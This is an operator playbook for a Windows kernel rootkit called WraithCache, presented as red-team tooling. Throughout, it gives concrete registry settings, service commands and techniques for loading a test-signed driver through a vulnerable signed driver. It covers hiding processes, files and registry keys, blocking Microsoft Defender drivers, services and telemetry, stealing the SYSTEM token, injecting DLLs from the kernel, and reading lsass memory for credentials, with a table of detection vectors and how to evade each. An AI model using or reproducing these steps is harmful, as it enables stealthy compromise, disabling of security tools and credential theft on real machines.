# WraithCache in a Red Team engagement - operator playbook

Scope: authorised engagements only. Every capability below is measured on
UMBRA-LAB (Windows build 26300) and documented in `RING0_VM_TEST.md` /
`SCOREBOARD.md`; the registry values are the same ones the driver reloads every
250 ms, so the whole posture can be dialled up or down at runtime.

Policy key: `HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters`.

## 1. Capability map

| Capability | What it does | ATT&CK |
|---|---|---|
| DKOM `ActiveProcessLinks` (`DkomOn`, `HideImages`) | process disappears from `tasklist`, `ps`, `SystemProcessInformation`, Process Explorer | T1014, T1564.008 |
| `CidOn` | `PspCidTable` slot swapped for a decoy object; `OpenProcess`/handle lookups on the hidden pid fail | T1014 |
| `ObOn` / `StripOn` / `StripMask` | object callback strips handles (`PROCESS_TERMINATE` by default) to hidden processes - `TerminateProcess`/`taskkill` by the blue team returns ACCESS_DENIED | T1562.001 |
| `HidePaths` (+ minifilter), `HideRegKeys`, `HideRegValues`, `DenyAccess` | files/dirs and registry keys/values gone from enumeration; `DenyAccess` fails the open | T1564.001, T1112 |
| `ProtectImages`/`ProtectLevel`/`ProtectSig`/`ProtectSec` | target process gets a PPL protection trio (e.g. `0x61/0x62/0x12`); `OpenProcess(PROCESS_TERMINATE)` -> ACCESS_DENIED, even for another admin | T1562.001 |
| `BlockProcs` | process-creation notify denies the image (`CreationStatus=ACCESS_DENIED`) - an EDR service cannot come back up | T1562.001 |
| `BlockImages` | kernel image load notify patches the entry point -> `ACCESS_DENIED` at load - an EDR/AV `.sys` driver cannot load | T1562.001 |
| `WfpOn`/`WfpPort`/`WfpApps` | kernel WFP block filters for listed images on the port (EDR cloud telemetry: 443), no firewall rule objects | T1562.006 |
| `StealImages`/`StealPid` | `EPROCESS.Token` swapped for the System token (0x248 on 26100+, refcounted) -> the process runs as SYSTEM | T1134.001 |
| `InjectDll` + `InjectTid`/`InjectImages` | user-mode APC from kernel: `LdrLoadDll` in the target thread -> DLL loaded without `CreateRemoteThread`/`WriteProcessMemory` | T1055.004 |
| `IOCTL_KM_READ` 0x808 | kernel read of any address of a target (PPL processes included, no handle): `KM_READ_IO{st,got,base,data[1024]}`, `addr=0` -> image base | T1003, T1055 |
| `ElevatePid`/`ElevateHandle`/`ElevateMask` | OR `GrantedAccess` in a process handle table (e.g. a `PROCESS_QUERY_LIMITED_INFORMATION` handle on lsass `0x1000` -> `0x1FFFFFFF`) | T1134 |
| syscall channel (`wcchan serve`, cmds 0-3) | status, reload, `read` and `handle` over the dxgkrnl vtable hook - works with `DevOn=0` (no device object, no handle) | T1014 |
| `IOCTL_KM_HANDLE` 0x809 (GetProcHandle) | kernel open (`ObOpenObjectByPointer`, AccessMode=KernelMode) from the driver, handle handed to the caller with `PROCESS_ALL_ACCESS` - lsass (PPL) included, `ReadProcessMemory` works from user mode | T1134 |
| `PrivPid`/`PrivBits` (GetFullPrivs) | token boost in place: 35/35 privileges enabled, IL 0x4000, token user -> S-1-5-18 (`whoami` = `nt authority\system`) | T1134.001, T1068 |
| dxgkrnl vtable hook (`CommPid`/`CommHandle`, `wcchan.c`) | ring0<->ring3 command channel with no device and no new driver object | OPSEC (avoids the device tab of an ARK) |
| `wcboot.c` | kernel-side loader: `MmLoadSystemImageEx` + driver object in pool, no service key, no `\Driver\<name>` | OPSEC |
| ring-3 layer (`src/`, Detours NTAPI hooks) | same hides for a fixed process list + `C2Ips` removed from TCP tables + AMSI patch | T1562.001 |

## 2. Kill chain in practice

### 0. Pre-flight on the target

- `winver` / build: offsets for `Protection` (0x5FA) and `Token` (0x248) are per
  build (26100+; 19041..22631 token at 0x4B8). `Protection` trio read from a real
  PPL process first (`kmprobe --ppl <pid>` on `csrss.exe`) and copied to the
  policy, never invented.
- HVCI / Secure Boot / test signing: the driver is test-signed -> needs a DSE
  bypass (DseLoader with the signed vulnerable `ufudev64.sys`, or a mapped driver).
  Consequences: DseLoader needs **Admin** and, first run, **internet access to
  fetch `ntoskrnl.pdb`** (msdl.microsoft.com outbound) -> that is the noisy moment.
- `DevOn` stays **0**: no `\Device\WincacheKm`, no `\GLOBAL??` symlink. Use the
  dxgkrnl vtable channel (`wcchan.c`) to reload policy / read status; `kmprobe`
  is lab-only tooling.

### 1. Load (the one loud step)

```
sc create wincache_km type= filesys start= demand binPath= C:\...\wincache_km.sys
sc.exe query wincache_km
DseLoader.exe --svc wincache_km          # flips the DSE callback, starts, restores
```
After the driver is running: `sc delete wincache_km` (the driver object survives,
the service key does not), or load with `wcboot` so the service key never exists.
Create the minifilter instance (`Instances\WRCK Instance`, `DefaultInstance`,
`Altitude 370080`) only if file/dir hiding is wanted; the instance name must not
match `HideRegKeys`.

### 2. Posture (defence evasion)

`reg add` the whole set in one pass - everything is hot: `State` 1 applies,
`State` 0 reverts PPL/token/vtable.

```
P=HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters
HideImages=wincache_*,<agent>.exe         DenyAccess=1     DkomOn=1
HidePaths=C:\ProgramData\WinCache         ObOn=1           CidOn=1
HideRegKeys=wincache_*                    StripOn=1        StripMask=1
HideRegValues=wincache_*                  State=1
```
- `StripMask=1` only (`PROCESS_TERMINATE`): stripping `VM_WRITE`/`SUSPEND_RESUME`/
  `CREATE_THREAD` makes `CreateProcess` of a hidden console app hang on 24H2+.
- Protect the payload: `ProtectImages=<agent>.exe`, `ProtectLevel=0x61`,
  `ProtectSig=0x62`, `ProtectSec=0x12` (csrss/services trio; `lsass` is
  `0x41/0x60/0x08`, `SecurityHealthService` `0x51/0x60/0x12`).
- Freeze the defenders: `BlockProcs=MsMpEng.exe,NisSrv.exe`, `BlockImages=WdFilter.sys,WdNisDrv.sys`
  and `WfpOn=1 WfpPort=443 WfpApps=C:\ProgramData\Microsoft\Windows Defender\Platform\<ver>\MpDefenderCoreService.exe` (or `MsMpEng.exe`).
  BlockLists take effect on the *next* start/load; they don't kill what is already running.
- Not the same as "disable": PPL and handle stripping are on the **hidden**
  processes, so EDR cannot open them; the block lists are on the **EDR's** next
  start. Read `RING0_VM_TEST.md` for the exact measured effect of each.

### 3. Privilege: SYSTEM

```
StealImages=<agent>.exe      (or StealPid=<pid>)
```
The worker tick swaps the target's `EPROCESS.Token` for the System token on the
next tick (measured: `whoami` from a child = `nt authority\system`). Children
inherit. `State=0` restores the original token and releases the System
reference - always revert before unload. `--tok <pid>` (lab) shows the SID.

### 4. Execution: get the agent DLL somewhere legitimate

```
InjectDll=C:\ProgramData\WinCache\agent.dll
InjectImages=explorer.exe          -> up to 4 threads per matching pid
```
Kernel queues a user-mode APC whose `NormalRoutine` is `LdrLoadDll`; resolves
`\KnownDlls\ntdll.dll` export table once (no PEB walking), allocates the packed
`UNICODE_STRING` in the target and alerts the thread. No
`CreateRemoteThread`, no `VirtualAllocEx` from user mode, no LSASS handle.
One-shot per pid/tid; a thread inside the loader lock can eat the APC - that's
why 4 threads are queued. (Measured: marker DLL written from inside `ppltest.exe`).

### 5. C2

The agent beacons over its normal channel; the kernel side only has to keep the
process invisible, keep the network path clear (`WfpOn` blocks EDR, not the
agent), and hide the artefacts:
`HidePaths` + `HideRegKeys` + `HideRegValues` take out the file/registry trail
for anything doing an on-box triage. `C2Ips` (ring-3 layer) removes the agent's
connections from `GetTcpTable` for hooked processes.

### 6. Objectives

- Discovery: `AuxKlib` module list (`IOCTL_KM_AUX`) -> what drivers are loaded on
  the target (EDR filter drivers, sensors).
- Credential access: two routes now exist. (1) `kmprobe --read <pid>` /
  `IOCTL_KM_READ`: attach + read of the target address space from kernel, no
  handle -> lsass (PPL 0x41/0x60/0x08) returns `MZ...` at its image base; 1024
  bytes per call, loop over the image and the heap ranges. (2) `kmprobe --elev <pid>`:
  open lsass with `PROCESS_QUERY_LIMITED_INFORMATION` (`ReadProcessMemory` gives
  err=5), the driver ORs the handle entry's `GrantedAccess` to `0x1FFFFFFF`
  (`eleOld=0x1000 -> 0x1FFFFFFF`) and the same handle then reads `MZ` - that is
  the usermode dumper route (a Mimikatz-style PPL bypass without BYOVD).
  (3) `kmprobe --hget <pid>` (IOCTL 0x809, or `wcchan serve -hget <pid>` over the
  syscall channel): the driver's `ObOpenObjectByPointer` hands the
  caller a **full-access handle** to lsass (`st=0x0 access=0x1FFFFF`) and
  `ReadProcessMemory` on it returns `MZ` - the direct dumper route, no BYOVD.
  `PrivPid`/`PrivBits` boosts a process token in place (35/35 privileges, IL
  System, user SID S-1-5-18) when a full token is wanted instead of a stolen one.
  All measured on UMBRA-LAB (`RING0_VM_TEST.md`).
- Persistence: a self-signed driver cannot boot-start with DSE on -> persistence
  lives in the loader (a service/scheduled task that re-runs the loader at
  start), or in the hidden artefacts (`HidePaths`/`HideRegKeys`) so on-box
  cleanup misses them.

### 7. Teardown (leave nothing to hang a box)

```
State=0                 (restores PPL bytes, token, vtable hook, unblocks nothing)
CommPid/CommHandle removed (auto-unhook, measured)
sc stop wincache_km ; sc delete wincache_km
delete Parameters values, HidePaths dir content, %TEMP%\*DseLoader*.sys
```
Do **not** hot-unload while a hidden process or a stolen token is alive: the
token entry is dropped on process exit (no deref) and PPL restore runs from the
worker; `State=0` first, then stop.

## 3. What the blue team sees (and the counter)

| Vector | Seen by | Mitigation inside the design |
|---|---|---|
| Service creation / start of `wincache_km` | System 7045, `sc`, registry, Autoruns | `sc delete` right after load; `wcboot` (no service at all) |
| Kernel driver load (unsigned/test-signed) | Sysmon EID 6, CodeIntegrity, VBS/HVCI policy, vulnerable-driver blocklist on the loader | signed driver with a real cert, or map from kernel; `ufudev64.sys` may be blocklisted - check before (pool + cert-revocation results: `docs/BYOVD_ALTERNATIVES.md`) |
| `ntoskrnl.pdb` download from msdl | proxy/DNS logs | pre-resolve offsets offline (`kmprobe --off`) and feed the loader |
| Device `\Device\WincacheKm` + `\GLOBAL??` symlink | `devlist`, ARK device tabs | `DevOn=0` in production; comms through `wcchan` (dxgkrnl vtable) |
| `[WCRK-KM]` DbgPrint strings | `strings wincache_km.sys`, memory scan | strip DbgPrint before field use |
| Process gone from every list but its pid still answers in the CID | `OpenProcess` on the pid -> ACCESS_DENIED | `CidOn` decoy object (measured) |
| `Protection` byte changed on a non-Microsoft image | kernel tool comparing `PsProtection` with signer | use a trio that matches the binary's signer (or protect only Microsoft-ish payload names) |
| SYSTEM-owned process with a lab-user parent | 4688/account correlation | steal the token after the parent already exited / use `StealPid` on a child of a service |
| APC with `LdrLoadDll` | ETW Threat Intelligence APC events, image-load EID 7 with no remote thread | accepted: the load only happens when a thread is alerted |
| `UNICODE_STRING` + DLL path left in target memory | memory scan (strings) | not freed by the driver (small leak) - patch the buffer before using in a monitored env |
| Driver object exists but no service key | kernel object view (`t_drvobj`), PatchGuard unaffected | that is the point of `wcboot` |

## 4. Limits to state in a report

- Offset table is build-locked: 26100+ for PPL + Token (`Token` also 19041..22631
  at 0x4B8). Other builds -> the feature goes inert (`pplOff`/`tokOff` = 0), never
  writes garbage.
- Read and handle-open exist on **both** transports: the named device
  (`DevOn=1`, IOCTL 0x808/0x809) and the hidden syscall channel (`wcchan serve
  -read <pid> [addr] [size]` / `-hget <pid>`, cmds 2/3 - no device at all,
  measured with `DevOn` absent). 1024 bytes per call, no VAD enumeration inside
  the driver - the caller loops the ranges. Elevation (`ElevatePid`/`ElevateHandle`)
  is wired for 26100+ only and has no undo: the raised `GrantedAccess` lives as
  long as that handle.
- Comm channel operational note: one comm process at a time; a new
  `CommPid`/`CommHandle` pair is picked up by the 250 ms worker tick and
  re-hooks the clone (before that fix a fast re-publish left the hook on the
  dead surface and the commands silently went to the original function).
- `BlockImages` only acts on kernel images (pid 0) at load; `BlockProcs` only on
  creation. They do not kill running EDR processes.
- PPL on a non-store app is reverted by the exit notify; marking a store app
  (Notepad) as PPL kills it within seconds.
- The driver is test-signed (test signing / HVCI bypass needed); no `x86`.
- Kernel->user DLL injection needs a live thread in the target; the thread that
  delivers the APC may still fail inside `LdrLoadDll` (loader lock) - the image
  path queues 4 threads per pid.
- `wcboot` still requires the DSE bypass the first time; PatchGuard is not
  touched (no code patching outside the image-load callback's own MDL write).
- Everything reverts on `State=0` / unload: PPL bytes, token, vtable, WFP engine
  (dynamic session), filters.
